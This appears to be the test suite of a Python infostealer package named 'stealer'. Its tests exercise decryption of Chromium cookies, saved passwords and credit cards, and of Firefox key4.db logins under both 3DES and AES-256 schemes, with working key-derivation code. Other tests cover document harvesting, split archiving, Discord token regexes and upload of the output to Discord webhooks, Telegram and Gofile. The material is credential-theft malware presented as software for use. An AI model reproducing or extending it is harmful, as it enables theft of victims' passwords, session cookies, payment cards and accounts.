"""Offline tests: crypto round-trips, filters, archiving, upload fan-out.

DPAPI itself needs Windows, so keys are injected directly; everything below
runs on any OS.
"""

import base64
import hashlib
import hmac
import json
import os
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

from Crypto.Cipher import AES, DES3
from Crypto.Util.Padding import pad

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from stealer import docs, upload  # noqa: E402
from stealer.browser import chromium, firefox  # noqa: E402
from stealer.util import zip_dir  # noqa: E402


# --------------------------------------------------------------------------
# tiny DER writer (only the shapes key4.db uses)
# --------------------------------------------------------------------------
def der(tag: int, content: bytes) -> bytes:
    if len(content) < 0x80:
        return bytes([tag, len(content)]) + content
    length = len(content).to_bytes((len(content).bit_length() + 7) // 8, "big")
    return bytes([tag, 0x80 | len(length)]) + length + content


OID_3DES_PBE = bytes.fromhex("2a864886f70d010c050103")
OID_3DES_CBC = bytes.fromhex("2a864886f70d0307")


def _moz_key(global_salt, master, salt):
    hp = hashlib.sha1(global_salt + master).digest()
    pes = salt + b"\x00" * (20 - len(salt))
    chp = hashlib.sha1(hp + salt).digest()
    k1 = hmac.new(chp, pes + salt, hashlib.sha1).digest()
    tk = hmac.new(chp, pes, hashlib.sha1).digest()
    k2 = hmac.new(chp, tk + salt, hashlib.sha1).digest()
    k = k1 + k2
    return k[:24], k[-8:]


def moz3des_encrypt(global_salt, master, salt, data):
    key, iv = _moz_key(global_salt, master, salt)
    return DES3.new(key, DES3.MODE_CBC, iv).encrypt(pad(data, 8))


def pbe_blob(global_salt, salt, clear):
    inner = der(0x30, der(0x06, OID_3DES_PBE) + der(0x30, der(0x04, salt) + der(0x02, b"\x01")))
    return der(0x30, inner + der(0x04, moz3des_encrypt(global_salt, b"", salt, clear)))


def login_blob(key, iv, clear):
    inner = der(0x30, der(0x06, OID_3DES_CBC) + der(0x04, iv))
    body = der(0x30, der(0x04, firefox.CKA_ID) + inner + der(0x04, DES3.new(key, DES3.MODE_CBC, iv).encrypt(pad(clear, 8))))
    return base64.b64encode(body).decode()


# --- PBES2 / AES-256 variant (Firefox 144+) --------------------------------
OID_PBES2 = bytes.fromhex("2a864886f70d01050d")
OID_PBKDF2 = bytes.fromhex("2a864886f70d01050c")
OID_HMAC_SHA256 = bytes.fromhex("2a864886f70d0209")
OID_AES256_CBC = bytes.fromhex("60864801650304012a")


def pbes2_blob(global_salt, salt, iv14, clear, rounds=1000):
    from hashlib import sha1

    k = sha1(global_salt + b"").digest()
    key = hashlib.pbkdf2_hmac("sha256", k, salt, rounds, dklen=32)
    iv = b"\x04\x0e" + iv14
    encrypted = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(clear, 16))
    kdf = der(0x30, der(0x04, salt) + der(0x02, rounds.to_bytes(2, "big"))
              + der(0x02, b"\x20") + der(0x30, der(0x06, OID_HMAC_SHA256)))
    scheme = der(0x30, der(0x06, OID_PBKDF2) + kdf)
    cipher = der(0x30, der(0x06, OID_AES256_CBC) + der(0x04, iv14))
    return der(0x30, der(0x30, der(0x06, OID_PBES2) + der(0x30, scheme + cipher)) + der(0x04, encrypted))


def aes_login_blob(key, iv16, clear):
    inner = der(0x30, der(0x06, OID_AES256_CBC) + der(0x04, iv16))
    body = der(0x30, der(0x04, firefox.CKA_ID) + inner + der(0x04, AES.new(key, AES.MODE_CBC, iv16).encrypt(pad(clear, 16))))
    return base64.b64encode(body).decode()


# --------------------------------------------------------------------------
class ChromiumCryptoTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.key = os.urandom(32)
        self.keyring = chromium.Keyring(self.tmp)
        self.keyring._keys = [(b"v10", self.key), (b"v11", self.key)]

    def encrypt(self, text):
        nonce = os.urandom(12)
        cipher = AES.new(self.key, AES.MODE_GCM, nonce=nonce)
        body, tag = cipher.encrypt_and_digest(text.encode())
        return b"v10" + nonce + body + tag

    def test_gcm_round_trip(self):
        self.assertEqual(self.keyring.decrypt(self.encrypt("hunter2")), "hunter2")

    def test_unknown_prefix(self):
        self.assertEqual(self.keyring.decrypt(b"v20" + os.urandom(40)), "")

    def _cookie_db(self):
        db = self.tmp / "Cookies"
        conn = sqlite3.connect(db)
        conn.execute(
            "CREATE TABLE cookies (host_key, name, value, encrypted_value, path, "
            "expires_utc, is_secure, is_httponly)"
        )
        conn.execute(
            "INSERT INTO cookies VALUES ('.github.com','sid','',?,'/', 13300000000000000, 1, 1)",
            (self.encrypt("cookie-value"),),
        )
        conn.commit()
        conn.close()
        return db

    def test_cookie_export_is_netscape(self):
        lines = (self.tmp / "cookies.txt")
        self.assertEqual(chromium.dump_cookies(self._cookie_db(), self.keyring, lines), 1)
        text = lines.read_text()
        self.assertTrue(text.startswith("# Netscape HTTP Cookie File"))
        self.assertIn("#HttpOnly_.github.com", text)
        self.assertIn("cookie-value", text)

    def test_login_export(self):
        db = self.tmp / "Login Data"
        conn = sqlite3.connect(db)
        conn.execute("CREATE TABLE logins (origin_url, username_value, password_value)")
        conn.execute(
            "INSERT INTO logins VALUES ('https://a.test','bob',?)", (self.encrypt("pw"),)
        )
        conn.commit()
        conn.close()
        out = self.tmp / "pw.txt"
        self.assertEqual(chromium.dump_passwords(db, self.keyring, out), 1)
        self.assertIn("bob\tpw", out.read_text())

    def test_cards_with_null_month(self):
        db = self.tmp / "Web Data"
        conn = sqlite3.connect(db)
        conn.execute(
            "CREATE TABLE credit_cards (name_on_card, card_number_encrypted, "
            "expiration_month, expiration_year, nickname)"
        )
        conn.execute("INSERT INTO credit_cards VALUES (?,?,?,?,?)",
                     ("Bob", self.encrypt("4111"), None, None, "visa"))
        conn.commit()
        conn.close()
        out = self.tmp / "cards.txt"
        self.assertEqual(chromium.dump_cards(db, self.keyring, out), 1)
        self.assertIn("4111", out.read_text())


# --------------------------------------------------------------------------
class FirefoxTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.profile = self.tmp / "profile"
        self.profile.mkdir(parents=True, exist_ok=True)

        global_salt = os.urandom(20)
        key_material = os.urandom(32)

        conn = sqlite3.connect(self.profile / "key4.db")
        conn.execute("CREATE TABLE metadata (id TEXT, item1 BLOB, item2 BLOB)")
        conn.execute("CREATE TABLE nssPrivate (a11 BLOB, a102 BLOB)")
        conn.execute(
            "INSERT INTO metadata VALUES ('password', ?, ?)",
            (global_salt, pbe_blob(global_salt, os.urandom(20), b"password-check\x02\x02")),
        )
        conn.execute(
            "INSERT INTO nssPrivate VALUES (?, ?)",
            (pbe_blob(global_salt, os.urandom(20), key_material), firefox.CKA_ID),
        )
        conn.commit()
        conn.close()

        iv = os.urandom(8)
        (self.profile / "logins.json").write_text(json.dumps({
            "logins": [{
                "hostname": "https://bank.test",
                "encryptedUsername": login_blob(key_material[:24], iv, b"alice"),
                "encryptedPassword": login_blob(key_material[:24], iv, b"s3cr3t"),
            }]
        }))

    def test_decrypt(self):
        out = self.tmp / "passwords.txt"
        self.assertEqual(firefox.dump_logins(self.profile, out), 1)
        text = out.read_text()
        self.assertIn("alice\ts3cr3t", text)

    def test_wrong_key_db_is_skipped(self):
        broken = self.tmp / "broken"
        broken.mkdir()
        (broken / "key4.db").write_bytes(b"not a database")
        self.assertEqual(firefox.dump_logins(broken, self.tmp / "b.txt"), 0)


class FirefoxAesTests(FirefoxTests):
    """Same flow but with the PBES2/AES-256 scheme of current Firefox."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.profile = self.tmp / "profile"
        self.profile.mkdir()

        global_salt = os.urandom(20)
        key_material = os.urandom(48)  # 48 bytes == AES-256 master key

        conn = sqlite3.connect(self.profile / "key4.db")
        conn.execute("CREATE TABLE metadata (id TEXT, item1 BLOB, item2 BLOB)")
        conn.execute("CREATE TABLE nssPrivate (a11 BLOB, a102 BLOB)")
        conn.execute(
            "INSERT INTO metadata VALUES ('password', ?, ?)",
            (global_salt, pbes2_blob(global_salt, os.urandom(32), os.urandom(14),
                                     b"password-check\x02\x02")),
        )
        conn.execute(
            "INSERT INTO nssPrivate VALUES (?, ?)",
            (pbes2_blob(global_salt, os.urandom(32), os.urandom(14), key_material),
             firefox.CKA_ID),
        )
        conn.commit()
        conn.close()

        (self.profile / "logins.json").write_text(json.dumps({
            "logins": [{
                "hostname": "https://bank.test",
                "encryptedUsername": aes_login_blob(key_material[:32], os.urandom(16), b"alice"),
                "encryptedPassword": aes_login_blob(key_material[:32], os.urandom(16), b"s3cr3t"),
            }]
        }))

    def test_decrypt(self):
        out = self.tmp / "passwords.txt"
        self.assertEqual(firefox.dump_logins(self.profile, out), 1)
        self.assertIn("alice\ts3cr3t", out.read_text())

    def test_wrong_key_db_is_skipped(self):
        broken = self.tmp / "broken"
        broken.mkdir()
        (broken / "key4.db").write_bytes(b"not a database")
        self.assertEqual(firefox.dump_logins(broken, self.tmp / "b.txt"), 0)


# --------------------------------------------------------------------------
class DocsTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.src = self.tmp / "docs"
        self.src.mkdir(parents=True, exist_ok=True)
        for name in ("a.pdf", "b.pdf", "c.exe", "dup.pdf"):
            (self.src / name).write_bytes(b"x" * 10)
        (self.src / "nested").mkdir()
        (self.src / "nested" / "deep.docx").write_bytes(b"x" * 10)
        self.out = self.tmp / "out"
        self._roots = docs.ROOTS
        docs.ROOTS = [(self.src, "Documents")]

    def tearDown(self):
        docs.ROOTS = self._roots

    def test_extension_filter(self):
        self.assertEqual(docs.extract(self.out), 4)
        self.assertFalse((self.out / "Documents" / "c.exe").exists())

    def test_dedupe_by_name_and_size(self):
        docs.extract(self.out)
        docs.extract(self.out)
        self.assertEqual(len(list((self.out / "Documents").rglob("*.pdf"))), 3)

    def test_nested_kept(self):
        docs.extract(self.out)
        self.assertTrue((self.out / "Documents" / "nested" / "deep.docx").is_file())


# --------------------------------------------------------------------------
class ArchiveTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.src = self.tmp / "src"
        self.src.mkdir(parents=True, exist_ok=True)
        for index in range(6):
            (self.src / f"f{index}.bin").write_bytes(os.urandom(4096))

    def test_split_parts_are_readable(self):
        parts = zip_dir(self.src, self.tmp / "arc", part_bytes=9000)
        self.assertGreater(len(parts), 1)
        import zipfile

        names = []
        for part in parts:
            with zipfile.ZipFile(part) as zf:
                self.assertIsNone(zf.testzip())
                names += zf.namelist()
        self.assertEqual(len(names), 6)

    def test_empty_dir(self):
        empty = self.tmp / "empty"
        empty.mkdir()
        parts = zip_dir(empty, self.tmp / "none", part_bytes=1000)
        self.assertEqual(len(parts), 1)


# --------------------------------------------------------------------------
class DiscordTests(unittest.TestCase):
    def test_regex_matches_common_shapes(self):
        classic = "MTAx" + "a" * 20 + "." + "b" * 6 + "." + "c" * 27
        mfa = "mfa." + "d" * 84
        found = set(__import__("stealer.discord", fromlist=["x"]).TOKEN_RE.findall(f"{classic} {mfa}"))
        self.assertIn(classic, found)
        self.assertIn(mfa, found)


# --------------------------------------------------------------------------
class UploadTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.part = self.tmp / "a.zip"
        self.part.write_bytes(b"zip")

    def test_part_size_prefers_smallest_limit(self):
        upload.config.DISCORD_WEBHOOK = "https://x"
        self.assertLess(upload.part_size(), 10 * 1024 * 1024)
        upload.config.TELEGRAM_BOT_TOKEN = ""
        upload.config.DISCORD_WEBHOOK = ""

    def test_deliver_collects_errors(self):
        upload.config.GOFILE_TOKEN = "t"
        upload.config.DISCORD_WEBHOOK = ""
        upload.config.TELEGRAM_BOT_TOKEN = ""
        original = upload.upload_gofile
        upload.upload_gofile = lambda p: "https://gofile/x"
        try:
            self.assertEqual(upload.deliver([self.part], "s"), {"gofile": ["https://gofile/x"]})
            upload.upload_gofile = lambda p: (_ for _ in ()).throw(RuntimeError("boom"))
            self.assertIn("error", upload.deliver([self.part], "s")["gofile"][0])
        finally:
            upload.upload_gofile = original
            upload.config.GOFILE_TOKEN = ""


if __name__ == "__main__":
    unittest.main(verbosity=2)
